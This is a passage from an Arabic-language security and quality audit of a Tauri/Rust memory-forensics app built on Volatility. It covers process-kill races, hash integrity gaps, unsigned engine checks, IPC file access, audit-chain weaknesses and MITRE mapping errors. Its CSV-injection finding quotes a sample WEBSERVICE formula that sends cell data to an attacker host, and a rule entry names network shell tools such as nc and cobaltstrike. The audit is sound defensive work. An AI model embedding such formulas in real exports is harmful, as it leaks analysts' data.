- **الخطورة:** High | **الحالة:** [مستنتج من الكود] (سلوك timeout الأساسي مغطى باختبار fake engine، لكن سيناريوهات الفشل/الإلغاء/التوازي غير مختبرة)
- **الموقع:** src-tauri/src/vol.rs:812-995 (run_plugin_full: عند deadline يُضبط timed_out=true ثم kill_at=None ويُستدعى kill_tree(pid) مرة واحدة مع تجاهل النتيجة (return value)، ثم join للـ threads؛ إن فشل kill تبقى العملية حية وتنتظر join للأبد. stderr thread يجمع كل stderr في Vec<u8> بلا حد). vol.rs:~317 (taskkill /PID /T /F). src-tauri/src/case.rs:1106 (state.scan.reset() globale؛ stop_scan يلغي scan الوحيد shared) وcase.rs:1159 (الفحص should_stop يتم مرة لكل plugin فقط، لا أثناءه).
- **كيف يحدث:** (1) إذا فشل taskkill (PID غير موجود/نفاد صلاحية/سباق) بعد deadline، لا تُعاد محاولة القتل ولا يُعاد ضبط kill_at، فتبقى run_scan_blocking عالقة تنتظر انتهاء العملية. (2) إذا ضغط المستخدم Stop قبل أن يُنشئ الـ child PID (أثناء resolve/تهيئة)، يُرفع stop flag لكن العملية تُنشأ بعد ذلك وتعمل حتى النهاية؛ لا يُفحص stop أثناء تشغيل الـ plugin. (3) ScanControl كائن واحد في AppState؛ تشغيل scan لقضية B يستدعي reset() فيمسح pid/stop لقضية A، وstop_scan يقتل PID الحالي فقط؛ تشغيلان متوازيان من نافذتين/أوامر IPC يفسدان حالة الإلغاء وقد يتركان عمليات Volatility/python يتيمة تستهلك RAM/CPU.
- **الأثر:** عمليات يتيمة، تجميد الواجهة/الخلفية، فشل إيقاف التحليل، نتائج جزئية/مختلطة، استهلاك موارد على صور 16/32GB، وصعوبة ضمان عدم تشغيل عمليات بعد إغلاق التطبيق.
- **الإصلاح:** اجعل ScanControl لكل scan/case (HashMap token -> cancel flag/pid) مع mutex/طابور يمنع تشغيل scan متوازٍ لنفس القضية أو يسمح به بأمان. أضف فحصًا دوريًا لـ stop flag أثناء poll loop (وليس بين plugins فقط). عند timeout/failure أعد محاولة kill (taskkill ثم TerminateProcess) وتحقّق من الخروج؛ إن فشل القتل لا تنتظر join بلا نهاية — أبلغ بخطأ واضح ونظّف الحالة. ضع حدًا أقصى لـ stderr وحجم raw (أو اقرأه streaming) واختبر الإلغاء في كل مرحلة زمنية (قبل spawn، أثناء التنفيذ، أثناء kill).

#### H-06 — ثغرات في سلامة hash صورة الذاكرة: الثقة بمدخل العميل وTOCTOU
- **الخطورة:** High | **الحالة:** [مستنتج من الكود]
- **الموقع:** src-tauri/src/case.rs:518-543 (create_case_blocking: يتحقق من وجود الصورة وحجمها ويقبل input.sha256 إذا كان 64 hex فقط، دون إعادة حساب hash للصورة)، case.rs:438-480 (hash_image_blocking: يسجّل size_before ويعيد فحص size_after فقط؛ لا يكشف تغيّر المحتوى بنفس الحجم أثناء الحساب ولا يقارن hash ثانيًا)، الواجهة تحسب hash ثم تستدعي create_case فيوجد فجوة TOCTOU بينهما.
- **كيف يحدث:** (أ) أي استدعاء IPC (أو XSS) يمكنه تمرير sha256 مزيف مع صورة مختلفة إلى create_case؛ القضية ستُخزّن hash لا يطابق الصورة، ثم يظهر "verified" لاحقًا فقط عند verify_image_hash (وسيفشل حينها، لكن السجل الأولي غير صحيح). (ب) إذا عُدّلت الصورة أثناء الحساب/بين الحساب والتحليل مع الحفاظ على نفس الحجم (مثلًا كتابة sectors أخرى)، لا يكتشف hash_image ذلك لأن المقارنة بالحجم فقط. (ج) رغم أن الملف يُفتح للقراءة فقط، لا يوجد قفل/تحقق بعد التحليل يضمن أن الصورة التي حُللت هي نفسها التي هُشّت.
- **الأثر:** سلسلة أدلة غير موثوقة: يمكن لقضية أن تحمل hash غير مطابق أو أن تُحلَّل صورة مختلفة عن المسجّل. هذا يضر بقبول الدليل أمام المحكمة/الطرف الآخر.
- **الإصلاح:** في create_case أعِد حساب SHA-256 للصورة داخل الـ backend (أو استخدم hash محسوبًا في نفس العملية مع مرجع/توقيع من hash_image) وقارنه بالمدخل قبل إنشاء القضية؛ إن اختلف ارفض بوضوح. أثناء hash_image تحقق من حجم + hash مرة ثانية أو استخدم فتح حصري/قفل قراءة/نسخ shadow إن أمكن؛ واعرض تحذيرًا عند أي تغيّر. قبل كل scan/export أعِد التحقق من hash الصورة أو ثبّت النتيجة في run record. أضف اختبارات لصورة معدلة بنفس الحجم ومدخل sha مزيف.

#### H-07 — CSV / Formula Injection في تصدير النتائج
- **الخطورة:** High | **الحالة:** [مستنتج من الكود] (الأثر يعتمد على فتح CSV في Excel/LibreOffice)
- **الموقع:** src-tauri/src/flags.rs:678-695 (flag_export_csv)، src-tauri/src/ioc.rs:609-652 (ioc_export_csv وcsv_cell)، src-tauri/src/yara.rs:114-167 (yara_export_csv).
- **كيف يحدث:** قيم من ذاكرة غير موثوقة (أسماء عمليات، command lines، مسارات، strings، تفاصيل YARA/IOC) تُكتب داخل خلايا CSV مع quoting فقط. إذا بدأت القيمة بـ = أو + أو - أو @ أو tab/CR، سيفسرها Excel/LibreOffice كصيغة عند فتح الملف. يمكن للمهاجم الذي يضع اسم عملية مثل =WEBSERVICE("http://attacker/?x="&A1) أو DDE/أوامر في صورة ذاكرة أن يجعل ملف CSV المُصدَّر ينفّذ سلوكًا عند فتحه.
- **الأثر:** تسريب بيانات، تنفيذ صيغ/أوامر على جهاز المحلل عند فتح CSV، وتلوث التقرير. هذه ثغرة كلاسيكية في أدوات DFIR التي تتعامل مع مدخلات مهاجم.
- **الإصلاح:** حيّد الخلايا التي تبدأ بـ = + - @ أو tab/CR (أضف بادئة ' أو مسافة/علامة اقتباس وفق معيار آمن مع توثيق ذلك، أو اكتب CSV بصيغة آمنة/UTF-8 مع حماية). لا تعتمد على quoting وحده. أضف اختبارات وحدات لقيم تبدأ بهذه المحارف في جميع المصدرات الثلاثة، ووثّق السلوك في README.

#### H-08 — التحديث التلقائي معطّل فعليًا وفشله صامت، ويتعارض مع ادعاء "لا شبكة افتراضيًا"
- **الخطورة:** High | **الحالة:** [مستنتج من الكود] (قوي: الصلاحيات غير موجودة في capabilities مقابل schema المولّد)
- **الموقع:** src/App.tsx:47-62 (useEffect عند بدء التشغيل يستدعي check() ثم downloadAndInstall() ثم relaunch()، ويلتقط أي خطأ بـ console.warn("update check failed") فقط)، src-tauri/capabilities/default.json:6-15 (لا يوجد updater:* ولا process:* بين الصلاحيات)، src-tauri/lib.rs (تسجيل tauri-plugin-updater وtauri-plugin-process)، src-tauri/gen/schemas/desktop-schema.json (تأكيد وجود صلاحيات updater:default/allow-check/allow-install وprocess:default/allow-restart منفصلة يجب منحها).
- **كيف يحدث:** عند إطلاق التطبيق تُستدعى check() من plugin-updater لكن الـ ACL في Tauri 2 يرفض الأمر لغياب الصلاحية، فيدخل التطبيق في catch ويكتب في console فقط. المستخدم لا يرى شيئًا: لا فحص تحديث ولا إشعار ولا خطأ. وإن أُضيفت الصلاحية ببساطة فسيصبح التطبيق يتصل بـ GitHub في كل إطلاق دون إذن المستخدم، مخالفًا README.md:226 ("The only outbound request is the symbol download you start").
- **الأثر:** لا يمكن تسليم تحديثات أمنية عبر الآلية المدمجة؛ الأخطاء صامتة؛ وعلى المدى الطويل مستخدمون على إصدارات قديمة. كما أن أي إصلاح سطحي للصلاحيات يخلق اتصالًا شبكيًا غير معلن عند البدء، ما قد يخيف مستخدمي DFIR الحساسين للخصوصية.
- **الإصلاح:** قرر سلوكًا واضحًا: إما فحص تحديث يدوي صريح فقط (زر في Settings) مع صلاحيات updater:* وprocess:allow-restart عند التفويض، أو فحص اختياري (opt-in) مع إعداد موافقة محفوظ وإشعار مرئي وشفافية كاملة حول الاتصال وعنوانه. أزل الفحص الصامت عند البدء أو اجعله لا يعمل إلا بموافقة. أظهر حالة التحديث/الخطأ في الواجهة وسجّل audit. اختبر التحديث الحقيقي من 2.1.1 إلى 2.1.2 على VM نظيف.

#### H-09 — سجل كل تشغيل لا يحفظ argv/engine hash/symbols folder في قاعدة البيانات أو التقارير
- **الخطورة:** High | **الحالة:** [مستنتج من الكود]
- **الموقع:** src-tauri/src/db.rs:308-320 (جدول plugin_runs: plugin, started_utc, finished_utc, exit_code, rows, duration_ms, ok, error فقط)، db.rs:1066-1079 (INSERT INTO plugin_runs بنفس الأعمدة)؛ لا توجد أعمدة argv/engine_path/engine_sha256/symbols_dir/vol_version. src-tauri/src/case.rs (كتابة argv في audit.log النصي فقط لبعض المسارات مثل run_scan/run_info؛ dump.rs وyara.rs لهما مسارات تشغيل منفصلة). src-tauri/src/report.rs:767 و1696-1703 (التقرير يطبع case.vol_version فقط ولا يعرض runs/argv/engine hash). README.md:70 يوعد: "Every run records the exact argv, engine path and hash, symbol folder, exit code and duration".
- **كيف يحدث:** plugin_runs لا يستطيع تمثيل argv/المحرك/المجلدات أصلًا. الاعتماد على audit.log النصي ليس مكافئًا: قد لا يُكتب لكل أمر (مثل YARA/بعض حالات الفشل)، وقابل للتعديل من المستخدم/البرامج، ولا يظهر في الحزمة كبيانات مهيكلة موقّعة بالكامل. التقارير المولّدة لا تحتوي الجدول الزمني للأوامر ولا لها argv/engine hash.
- **الأثر:** استحالة إعادة إنتاج التحليل بدقة من التقرير أو قاعدة البيانات؛ المحقق لا يستطيع إثبات أي محرك/إصدار/arguments أنتج نتيجة معينة. يضر بمتطلب "record Volatility version/plugins/argv in every report" وبالدفاع عن سلامة النتائج.
- **الإصلاح:** Schema v12: أضف إلى plugin_runs (أو جدول runs موسّع) أعمدة: argv_json، engine_path، engine_sha256 (ولكل ملفات المحرك أو وقت الفحص)، engine_label، vol_version، symbols_dir، offline، parallelism، timeout، raw_files، rows_truncated. اجعل كل مسارات التشغيل (info/scan/dump/YARA/verbose) تستخدم دالة تسجيل واحدة. أدرج هذه الحقول في التقارير (JSON على الأقل، وملخص في DOCX/PDF) وفي الحزمة الموقّعة. وسّع seal ليشمل runs hash.

#### H-10 — فحص سلامة المحرك غير موقّع ومُخزَّن عند البدء فقط، والمحرك الخارجي يتجاوز الفحص
- **الخطورة:** High | **الحالة:** [مستنتج من الكود]
- **الموقع:** src-tauri/src/vol.rs:388-462 (verify_engine يقرأ manifest.json من داخل مجلد المحرك نفسه ويتحقق من hashes الملفات؛ manifest غير موقّع؛ verify_bundled_in_background يُنفَّذ مرة واحدة عند setup؛ integrity_gate يعتمد على نتيجة مخزّنة anchored بـ GATE_DEADLINE 30s بعد أول scan ولا يعيد الفحص قبل كل تشغيل؛ engine_id يهشّ vol.py فقط للمحرك المضمّن)؛ resolve_engine يسمح بمسار خارجي قابل للتهيئة دون فحص.
- **كيف يحدث:** (أ) أي عملية/برمجية خبيثة تعمل بصلاحية المستخدم يمكنها تعديل ملف داخل engine/ (خاصة في تثبيت NSIS per-user تحت %LOCALAPPDATA% القابل للكتابة) وإعادة كتابة manifest.json لتطابق التعديل؛ الفحص سينجح. (ب) إذا عُدّل المحرك بعد الفحص عند بدء التطبيق وقبل/بين عمليات المسح، لن يُعاد الفحص أبدًا. (ج) تكامل manifest يقتصر على ملفات المحرك وليس عليه توقيع أو مصدر موثوق؛ والمحرك الخارجي المختار من المستخدم لا يفحص إطلاقًا. (د) engine_id يهشّ vol.py فقط، فقد تتغير plugins/Python/lib دون أن يتغير معرّف المحرك في السجل.
- **الأثر:** يمكن لمهاجم محلي تزوير "محرك موثوق" وتشغيل كود/تلاعب بالنتائج مع تقرير يقول إن المحرك سليم. ادعاء "إذا تغيّر بايت في engine يفشل التحقق" صحيح فقط ضد تغيير عرضي لا ضد خصم يستطيع الكتابة في مجلد المحرك.
- **الإصلاح:** وقّع manifest (أو قائمة hashes) بمفتاح ثابت في الكود/التحديث (نفس بنية توقيع الحزم)، وتحقق من التوقيع قبل استخدام القائمة. أعد التحقق قبل كل تشغيل أو استخدم مقارنة سريعة + فحص كامل دوريًا، واربط engine_sha256 الكلي (أو Merkle root) في كل run. أخرج المحرك المضمّن من مسار قابل للكتابة أو افحص أذونات المجلد. للمحرك الخارجي اجعل ذلك اختيارًا متقدمًا صريحًا مع تحذير أمني وتوثيق. حدّث README ليعكس النموذج التهديدي بدقة.

### 4.3 متوسط (Medium)

#### M-01 — أدلة قديمة تبقى بعد فشل إعادة الفحص، وبقايا تفريغ قديمة تختلط بالجديدة
- **الخطورة:** Medium | **الحالة:** [مستنتج من الكود]
- **الموقع:** src-tauri/src/case.rs:1345-1510 (parsers تستبدل/تدمج tables بحسب plugin؛ عند فشل plugin يُسجَّل run فاشل، لكن النتائج النموذجية السابقة من تشغيل ناجح سابق لا تُمحى، فيمكن أن يعرض التقرير نتائج قديمة مع أن آخر تشغيل فشل)، src-tauri/src/dump.rs:69-70 و137-182 (لا ينظّف dump_dir قبل التشغيل؛ يقرأ كل الملفات الموجودة في المجلد بما فيها من تشغيلات سابقة ثم replace_file_hashes يستبدل كل السجل القديم).
- **كيف يحدث:** (أ) نجح scan سابق وأنتج procs/net؛ ثم فشل scan لاحق في نفس plugin (timeout/خطأ) فتبقى صفوف procs القديمة وتُستخدم في rules/questions/report. (ب) تفريغ ملفات بفلتر PID A يترك ملفات في dump/؛ ثم تشغيل بفلتر PID B (أو فشل جزئي) يقرأ ملفات A+B ويستبدل file_hashes، أو تفشل العملية بعد كتابة ملفات جزئية. الملفات القديمة قد تظهر منسوبة إلى التشغيل الأخير.
- **الأثر:** نتائج مختلطة/قديمة، دلائل ملفات لا تنتمي للتشغيل الأخير، وصعوبة إثبات مصدر كل ملف.
- **الإصلاح:** اربط كل جدول نتائج برقم attempt/run id واعرض/صدّر الأحدث مع إخفاء صريح للقديم، أو احذف/أرشِف نتائج plugin قبل إعادة تشغيله. استخدم مجلد dump مؤقتًا جديدًا لكل تشغيل ثم انقل/أرشف، ونظّف القديم بعد النجاح فقط؛ أضف run_id إلى file_hashes.

#### M-02 — فحص YARA للملفات: temp بأسماء متوقعة، بلا timeout، وتشغيل Python خارج بوابة السلامة
- **الخطورة:** Medium | **الحالة:** [مستنتج من الكود]
- **الموقع:** src-tauri/src/yara.rs:240 (أسماء مؤقتة vexora-yara-<pid>-<n> في temp_dir مشترك)، yara.rs:245-269 و294-344 (اختيار python ثم Command::new ... .output() دون timeout على فحص الملفات؛ لا يمر عبر integrity_gate للمحرك المضمّن)، yara.rs:289 (فحص ملفات بدون ensure_open؛ يمنع الكتابة عند sealed لكنه لا يمنع القراءة/التشغيل على قضية sealed).
- **كيف يحدث:** (أ) أسماء مؤقتة يمكن توقعها في %TEMP% قد تسمح لمهاجم محلي بسباق/تلاعب بالسكربت/JSON بين الكتابة والتشغيل (symlink/junction أو استبدال ملف) رغم أن المجلد temp للمستخدم عادة. (ب) فحص ملف كبير/قاعدة YARA بطيئة قد يعلّق العملية بلا timeout ولا إمكانية إلغاء واضحة. (ج) استخدام python المضمّن أو PATH دون نفس فحص سلامة المحرك قد يسمح بتشغيل بايثون/حزمة yara-x مخترقة.
- **الأثر:** تعليق الخدمة، احتمال تلاعب محلي، واتساق أمني أقل من باقي المسارات.
- **الإصلاح:** أنشئ temp dir عشوائيًا بصلاحيات مقيدة (tempfile crate) واحذفه بعد الاستخدام، مرّر الملفات عبر stdin إن أمكن، استخدم timeout + kill tree، ومرّر التشغيل عبر نفس دالة المحرك/السلامة. أضف ensure_open للقراءة على القضايا المختومة إن كانت السياسة تمنع أي عمل بعد الختم.

#### M-03 — أوامر IPC واسعة تسمح بقراءة/كتابة ملفات محلية خارج نطاق القضية
- **الخطورة:** Medium | **الحالة:** [مستنتج من الكود]
- **الموقع:** src-tauri/src/ioc.rs:582-603 (read_text_file يقرأ أي مسار يزوده الـ frontend حتى 4MiB)، ioc.rs:609-642 (ioc_export_csv يكتب إلى أي مسار يزوده المستدعي)، flags.rs:678-697 (flag_export_csv)، yara.rs:114-167 (yara_export_csv)؛ capabilities/default.json لا يقيّد أوامر التطبيق المخصصة الـ 59 (لا permissions مخصصة في المشروع).
- **كيف يحدث:** إذا تمكن مهاجم من تنفيذ JS داخل WebView (مثلًا عبر ثغرة مستقبلية في React/WebView أو عرض محتوى غير موثوق)، فإنه يستطيع استدعاء أي أمر: read_text_file لقراءة ملفات حساسة (مفاتيح SSH، مستندات، ملفات تعريف)، وكتابة CSV إلى مسارات (مثل مجلد Startup) أو dump/restore. لا نعلم وجود XSS حاليًا (React escaping سليم وCSP قوي)، لذلك conditional على اختراق الـ frontend.
- **الأثر:** تصعيد من XSS إلى قراءة/كتابة ملفات على الجهاز بصلاحيات المستخدم. حتى مع غياب XSS، هذا يخالف مبدأ least privilege.
- **الإصلاح:** قيّد read_text_file إلى مجلد القضية/raw أو إلى امتدادات ومسارات مسموحة (canonicalize + منع traversal)، وقيّد export CSV إلى مجلد القضية أو استخدم dialog save ثم تحقق من المسار. أضف تنقية للمسارات في كل أمر ملف. استخدم Tauri permissions/capabilities مخصصة لأوامر التطبيق إن أمكن، أو قسّم الأوامر الحساسة لتمر عبر كائن جلسة/رمز. أضف اختبارات ترفض مسارات خارج المسموح.

#### M-04 — سلسلة audit غير مفتاحية وقابلة لإعادة الحساب، وتوقيع الختم اختياري
- **الخطورة:** Medium | **الحالة:** [مستنتج من الكود]
- **الموقع:** src-tauri/src/db.rs:1472-1538 (audit hash = SHA-256(prev + الحقول) بلا HMAC/مفتاح؛ verify_chain يعيد الحساب من الصفوف نفسها؛ أي شخص لديه وصول لقاعدة البيانات يستطيع إعادة كتابة صفوف وإعادة بناء السلسلة بالكامل)، seal.rs:731-753 (في حال عدم وجود signature/publicKey تُقبل الحزمة كصحيحة وتُعرض "غير موقّعة")، verify/src/main.rs:336-355 (التوقيع اختياري).
- **كيف يحدث:** مستخدم/برمجية محلية تعدّل forensic-studio.db وتعيد حساب hash chain ثم تضيف/تحذف صفوفًا؛ السلسلة تبقى صحيحة. الحزمة غير الموقّعة تمر. الختم الموقّع يوفر حماية جزئية فقط للحقول الموقّعة (وهي ناقصة أصلًا C-01).
- **الأثر:** سلسلة الحيازة (chain of custody) تعطي إحساسًا زائفًا بالحماية؛ التلاعب المحلي لا يُكتشف إلا إذا وُجدت نسخة خارجية من head/تم توقيعها. الأطراف الخارجية قد تقبل حزمة غير موقّعة.
- **الإصلاح:** اعتبار الختم الموقّع إلزاميًا للحزم الرسمية، وسجّل head السلسلة دوريًا في مكان خارجي (export/print/توقيع). استخدم HMAC بمفتاح محمي أو توقيع Ed25519 لكل دفعة audit عند الإغلاق. وحتى عند استخدام مفتاح محلي، وثّق النموذج التهديدي بوضوح (حماية من تعديل الملفات/النسخ الاحتياطي وليس من مستخدم لديه وصول كامل للجهاز).

#### M-05 — قواعد MITRE بها أخطاء، وخريطة الواجهة تعرض persistence فقط
- **الخطورة:** Medium | **الحالة:** [مستنتج من الكود]
- **الموقع:** src-tauri/rules.default.json:32-62 (PS-002 -> T1218 System Binary Proxy Execution لأي script host بمعامل URL/temp/UNC، وهو overbroad)، rules.default.json:133-152 (PS-006: Office/document-reader يبدأ عملية ابنة -> T1566 Phishing بدل T1204/T1059)، rules.default.json:158-180 (PS-007: أي اسم مثل nc/ncat/psexec/beacon/cobaltstrike -> T1003 OS Credential Dumping وهو خطأ لمعظمها)، rules.default.json:260-281 (NS-002 منافذ مشبوهة -> T1571)، rules.default.json:298-306 (NS-004 أي اتصال تابع لعملية مفرزة -> T1071)، rules.default.json:314-323 (MS-001 RWX -> T1055)؛ src/pages/AnalysisPage.tsx:349-365 (data.attack يُبنى من persistFindings فقط)، AnalysisPage.tsx:1181 (تنويه rule-based-mapping-needs-review).
- **كيف يحدث:** عند وجود findings من process/network تُحسب rule IDs مع تصنيف ATT&CK خاطئ يُصدَّر في findings/report؛ أما بطاقة ATT&CK في الواجهة فلا تعرض إلا persistence findings، فتبدو الخريطة ناقصة/مضللة. التصنيفات الخاطئة تضر بسمعة التقرير أمام محلل متمرس أو محكمة.
- **الأثر:** attributions خاطئة، وصف "Phishing" لعملية عادية، و"Credential Dumping" لأداة شبكة، وMITRE ناقص في الواجهة؛ وهذا خلاف متطلب دقة mapping.
- **الإصلاح:** وسّع الخريطة لتشمل كل findings مع حالات "needs review" منفصلة، صحّح القواعد (T1566 فقط عند دليل بريد/مرفق/رابط، PS-007 يقسم حسب السلوك/الاسم لا اسم واحد، PS-002 يربط T1059/T1105 حسب الحالة)، أضف مرجعًا لكل قاعدة في rules.default.json ومُراجعًا بشريًا. أضف اختبارات مصنّفة على محفظة findings واقعية (benign + malicious) لقياس false positive rate، وليس fixture واحدًا نظيفًا.

#### M-06 — بوابة الإصدار (CI) حمراء كما هي: cargo fmt يفشل و lint warnings
- **الخطورة:** Medium | **الحالة:** [مؤكد بالتنفيذ]
- **الموقع:** src-tauri/build.rs:69,88؛ src-tauri/src/case.rs:114,1036,1499؛ src-tauri/tests/b1_info_not_stored.rs؛ src-tauri/tests/os_family_null_effect.rs؛ src-tauri/tests/run_scan_info_derives_os.rs؛ .github/workflows/ci.yml و .github/workflows/clean-build.yml (كلاهما يشغّل cargo fmt --all -- --check)؛ src/App.tsx:64، src/components/TitleBar.tsx:7، src/pages/YaraPanel.tsx:169، src/store/caseStore.tsx:203,419,465، src/store.tsx:34,41,137 (9 lint warnings).
- **كيف يحدث:** commit 39751c5 كما هو: fmt check يفشل بـ exit 1، وnpm run lint يخرج 0 مع 9 تحذيرات (CI لا يفشل عليها حاليًا). أي pipeline يعتمد على هذه الـ workflows سيفشل في خطوة fmt.
- **الأثر:** لا يمكن الاعتماد على CI كبوابة إطلاق؛ احتمال تسليم نسخة غير منسقة/مختلفة عن المختبر؛ تحذيرات hooks قد تخفي عيوب React (dependencies ناقصة) لاحقًا.
- **الإصلاح:** شغّل cargo fmt --all، أصلح تحذيرات ESLint (أو أضف eslint-disable مبررًا)، اجعل lint يفشل على أي تحذير (--max-warnings 0) إن كان فريقكم جاهزًا، وأعد تشغيل CI كاملًا حتى الأخضر. أضف cargo fmt/build إلى pre-commit أو task محلي.

#### M-07 — اعتماديات Rust فيها تحذيرات unmaintained/unsound/yanked
- **الخطورة:** Medium | **الحالة:** [مؤكد بالتنفيذ]
- **الموقع:** src-tauri/Cargo.lock:380 (chrono 0.4.45 — RUSTSEC-2026-0543 unmaintained)، Cargo.lock:2845 (proc-macro-error 1.0.4 — RUSTSEC-2024-0370 unmaintained)، Cargo.lock:1318 (glib 0.18.5 — RUSTSEC-2024-0429 unsound، يفضل >=0.20؛ غالبًا عبر GTK/Linux فقط)، Cargo.lock:2742 (pin-project-lite 0.2.18 yanked)، Cargo.lock:3430/3452/3461 (serde/serde_core/serde_derive 1.0.229 yanked)، Cargo.lock:3611/3622 (sha2 0.11.2 yanked).
- **كيف يحدث:** cargo audit يخرج 0 لكنه يطبع التحذيرات أعلاه على 520 crate. glib unsound قد لا يؤثر على بناء Windows إن كانت التبعية Linux-only، لكنها تبقى في شجرة الاعتماديات.
- **الأثر:** مخاطر سلسلة توريد/ثغرات مستقبلية، صعوبة اجتياز مراجعات أمنية للعملاء، وربما كسر تحديثات cargo لاحقًا بسبب yanked crates.
- **الإصلاح:** رقّ glib/gtk أو استثنها إن كانت Linux-only؛ استبدل/حدّث chrono وproc-macro-error إن أمكن؛ ثبّت إصدارات non-yanked لـ serde/sha2/pin-project-lite عبر cargo update؛ أضف cargo audit إلى CI مع سياسة فشل للـ vulnerabilities ومراجعة موثقة للتحذيرات.

#### M-08 — ترجمة ناقصة ونصوص إنجليزية ثابتة في واجهة عربية
- **الخطورة:** Medium | **الحالة:** [مستنتج من الكود] (لم تُختبر الواجهة بصريًا)
- **الموقع:** src/pages/SettingsPage.tsx:434-456 (قسم "Enrichment API keys" كامل بالإنجليزية: الحالة configured/not set، الأزرار Save keys/Clear all، Labels VirusTotal API key وغيرها)، إضافة إلى عناوين جداول إنجليزية ثابتة في AnalysisPage وQuestionsPage وYaraPanel (PROCESS/STATE/OWNER/REMOTE وStart/Protection/Provider/Process وOffset/Component وغيرها)؛ app.css:792,803,931,975-976 (قيم left/right مطلقة قد لا تنعكس في LTR)؛ store.tsx:104-110 يضبط lang/ dir ديناميكيًا وi18n.ts يحتوي 584 مفتاحًا كاملة ar/en (تحقق آلي من عدم وجود قيم فارغة وتطابق placeholders).
- **كيف يحدث:** تبديل اللغة إلى العربية يترك قسم مفاتيح API وبعض رؤوس الجداول بالإنجليزية؛ في الإنجليزية بعض التخطيطات قد لا تنعكس بالكامل. المصطلحات التقنية يجوز إبقاؤها إنجليزية، لكن هنا جمل/أزرار/حالات كاملة غير مترجمة.
- **الأثر:** تجربة غير متسقة للمستخدم العربي وادعاء "Arabic-first" غير مكتمل؛ صعوبة للمستخدم غير الإنجليزي.
- **الإصلاح:** استخرج كل النصوص الثابتة إلى i18n.ts (أضف مفاتيح للقسم والجداول)، استخدم logical properties في CSS (margin-inline-start/end، inset-inline) بدل left/right، وراجع الشاشتين ar/en بصريًا. أضف اختبار لقطات أو اختبار ثابت يمنع النصوص الحرفية غير المترجمة (eslint rule أو فحص i18n).

#### M-09 — استهلاك ذاكرة/قرص غير محدود من stderr/stdout وprobe بلا timeout
- **الخطورة:** Medium | **الحالة:** [مستنتج من الكود]
- **الموقع:** src-tauri/src/vol.rs:812-995 (خيط stderr يجمع كل البايتات في Vec<u8> قبل strip_progress؛ خيط stdout يكتب كل شيء إلى ملف raw بلا حد، مع الاحتفاظ بحد 8MiB في الذاكرة فقط RAW_HEAD_LIMIT في vol.rs:20 وحد 100k rows MAX_ROWS في vol.rs:24)، vol.rs:590 (verbose_help يشغّل -vv -h بلا timeout)، vol.rs:676 (probe يشغّل -q -h بلا timeout).
- **كيف يحدث:** محرك خارجي/plugin معطوب/صورة تولّد stderr ضخمًا أو JSONL ضخمًا قد يستهلك RAM حتى OOM (stderr) أو يملأ القرص (raw) رغم cap الصفوف. استدعاء vol_plugins أو probe لمحرك معلّق ينتظر بلا حد.
- **الأثر:** تعليق/انهيار التطبيق أو امتلاء القرص على قضايا كبيرة (8/16/32GB)؛ تجربة سيئة على محرك خارجي معطل.
- **الإصلاح:** حدّ أقصى لـ stderr (مثل 1MiB مع الاحتفاظ بالذيل) واقرأه streaming؛ حدّ حجم raw أو اكتبه streaming مع quota؛ أضف timeout + kill لمخرجات probe/verbose_help؛ أظهر للمستخدم سبب الفشل.

### 4.4 منخفض (Low)

#### L-01 — تقليم النتائج (truncation) لا يظهر بوضوح في ملخص القضية والتقارير
- **الخطورة:** Low | **الحالة:** [مستنتج من الكود]
- **الموقع:** src-tauri/src/vol.rs:20 و24 (RAW_HEAD_LIMIT 8MiB وMAX_ROWS 100000)، vol.rs:891-910 (يمنع إضافة صفوف بعد MAX_ROWS ويحد head)، src-tauri/src/case.rs (العلم truncated يُسجَّل في RunOutput/نص audit فقط؛ CaseDetail والتقارير لا تعرض بوضوح أن النتائج اقتُطعت).
- **كيف يحدث:** plugin ينتج أكثر من 100k صف (malfind/filescan/yarascan على ذاكرة كبيرة) فتُقص النتائج بصمت من وجهة نظر التقرير. قاعدة "capped and flagged, never silently truncated" غير مكتملة.
- **الأثر:** محلل يبني استنتاجًا على قائمة ناقصة دون تنويه بارز في التقرير.
- **الإصلاح:** أضف حقل truncated وعدد الصفوف الأصلي/المحفوظ إلى RunOutput وCaseDetail وReport، وأظهر شارة تحذير في الواجهة والتقرير.

#### L-02 — مسار symbols قديم "Forensic Studio" بعد إعادة التسمية إلى VEXORA
- **الخطورة:** Low | **الحالة:** [مستنتج من الكود]
- **الموقع:** src-tauri/src/vol.rs:158 (المسار الافتراضي %LOCALAPPDATA%/Forensic Studio/symbols).
- **كيف يحدث:** المستخدم/التطبيق يستخدم مسارًا باسم قديم؛ قد توجد رموز سابقة في مجلد آخر أو يختلط على المستخدم مكان الرموز.
- **الأثر:** ارتباك تشغيلي/دعم فني، واحتمال عدم العثور على symbols من إصدار سابق، لكنه لا يكسر الوظيفة إن كان المسار قابلًا للتهيئة.
- **الإصلاح:** انقل إلى %LOCALAPPDATA%/VEXORA/symbols مع migration ينسخ/يكتشف المسار القديم، ووثّق المسار.

#### L-03 — README يبالغ في أرقام وادعاءات غير مطابقة للواقع
- **الخطورة:** Low (لكن مهم للمصداقية) | **الحالة:** [مؤكد بالتنفيذ]
- **الموقع:** README.md:14 (شارة 174 tests)، README.md:124 (174 test وzero warnings)، README.md:70 (كل تشغيل يسجل argv/engine/symbols)، README.md:79 (34 allow-listed)، README.md:226 (لا شبكة افتراضيًا)؛ مقابل النتائج: 172 اختبارًا، 9 lint warnings، fmt يفشل، plugin_runs بلا argv، 33 plugin في plugins.ts/34 في allow-list، وفحص التحديث في App.tsx:47-62.
- **كيف يحدث:** الوثائق كُتبت لنسخة سابقة/طموحة ولم تُحدَّث مع الكود؛ بعضها يعترف بعدم التحقق في قسم "Not yet verified" لكن الأرقام المعلنة في المقدمة تبقى مضللة.
- **الأثر:** فقدان ثقة العملاء/المدققين، تكرار الادعاءات في العروض/الموقع، ومخاطر قانونية إن اعتمد عليها عميل.
- **الإصلاح:** حدّث الأرقام من مخرجات آلية، أزل الادعاءات غير المثبتة أو ضعها في قسم "planned/not verified"، وأضف فحص CI يفشل إذا اختلف عدد الاختبارات أو إذا كانت هناك تحذيرات.

---

## 5. تحليل المحاور المطلوبة

### 5.1 الأمن (Security) — معاملة صورة الذاكرة كمدخل خبيث
- **XSS:** لا يوجد dangerouslySetInnerHTML/innerHTML/eval/window.open في src؛ React escaping سليم؛ CSP قوي مع استثناء style-src 'unsafe-inline' (منخفض الخطورة). HTML report يهرّب الحقول عبر esc. لا نؤكد وجود XSS.
- **Command/argument injection:** لا shell؛ التشغيل عبر Command::new مع argv منفصل وقائمة allow-list؛ extra args لـ dump (pid/filter) تمر كوسائط منفصلة. لا ثغرة shell injection مؤكدة. wildcard/filters في YARA عبر ملف/argv.
